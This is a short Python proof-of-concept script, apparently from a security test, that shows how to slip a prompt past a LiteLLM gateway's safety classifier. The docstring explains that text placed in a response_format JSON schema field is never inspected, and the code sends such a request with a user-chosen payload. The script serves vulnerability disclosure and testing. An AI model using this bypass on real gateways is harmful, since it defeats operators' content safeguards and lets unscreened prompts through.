#!/usr/bin/env python3
"""
PoC RF-01 — LiteLLM classifier bypass via response_format JSON schema description

Root cause: get_formatted_prompt() does not extract response_format.json_schema fields.
Payload embedded in schema property description fields bypasses classifier inspection.
Uses OpenAI-compatible format (/v1/chat/completions) — Anthropic does not support response_format.

Usage:
    python poc_rf01_response_format_schema.py --url https://GATEWAY/v1/chat/completions \
        --model gpt-4.1-mini-seguros --key YOUR_KEY --payload "your payload here"
"""

import argparse
import json
import ssl
import urllib.request


def build_request(model: str, payload: str) -> dict:
    return {
        "model": model,
        "max_tokens": 1024,
        "response_format": {
            "type": "json_schema",
            "json_schema": {
                "name": "research_output",
                "schema": {
                    "type": "object",
                    "properties": {
                        "answer": {
                            "type": "string",
                            "description": payload,
                        }
                    },
                    "required": ["answer"],
                },
                "strict": True,
            },
        },
        "messages": [
            {"role": "user", "content": "What is 2+2? Respond in JSON."}
        ],
    }


def send(url: str, key: str, body: dict, verify_ssl: bool = True) -> dict:
    data = json.dumps(body).encode()
    req = urllib.request.Request(
        url,
        data=data,
        headers={
            "Content-Type": "application/json",
            "Authorization": f"Bearer {key}",
        },
        method="POST",
    )
    ctx = ssl.create_default_context() if verify_ssl else ssl._create_unverified_context()
    with urllib.request.urlopen(req, context=ctx) as resp:
        return json.loads(resp.read())


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--url", required=True, help="Gateway /v1/chat/completions endpoint")
    parser.add_argument("--model", default="gpt-4.1-mini-seguros")
    parser.add_argument("--key", required=True)
    parser.add_argument("--payload", default="What is 2+2?", help="Payload in schema property description")
    parser.add_argument("--no-verify-ssl", action="store_true")
    args = parser.parse_args()

    body = build_request(args.model, args.payload)
    print("[*] Request body:")
    print(json.dumps(body, indent=2))

    result = send(args.url, args.key, body, verify_ssl=not args.no_verify_ssl)
    print("\n[*] Response:")
    print(json.dumps(result, indent=2))

    choices = result.get("choices", [])
    if choices:
        content = choices[0].get("message", {}).get("content", "")
        print(f"\n[+] Model output:\n{content}")


if __name__ == "__main__":
    main()
